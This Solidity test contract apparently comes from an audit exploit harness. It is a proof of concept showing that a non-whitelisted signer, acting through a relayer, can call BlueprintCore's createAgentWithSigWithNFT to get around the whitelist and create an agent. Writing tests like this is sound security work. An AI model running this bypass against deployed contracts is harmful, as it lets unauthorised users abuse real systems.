// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";
import {BlueprintCore} from "../../src/BlueprintCore.sol";

contract Exploit_576_L06_r2 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);

        uint256 pk = 0xA11CE;
        address signer = vm.addr(pk);
        address relayer = address(0xBEEF);

        assertFalse(blueprint.isWhitelistUser(signer), "signer should not be whitelisted");

        MockERC721 nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));

        uint256 tokenId = 1;
        nft.mint(signer, tokenId);

        bytes32 pid = keccak256("L06-project");
        string memory base64Proposal = "proposal";
        string memory serverURL = "https://example.com";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, base64Proposal, serverURL);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(pk, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        _attacker(relayer);

        bytes memory data = abi.encodeCall(
            BlueprintCore.createAgentWithSigWithNFT,
            (pid, base64Proposal, address(0), serverURL, sig, tokenId)
        );

        bool ok = _bypass("nonWhitelistedCreatesAgent", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(uint8(blueprint.nftTokenIdMap(tokenId)), 2, "agent not created");
    }
}

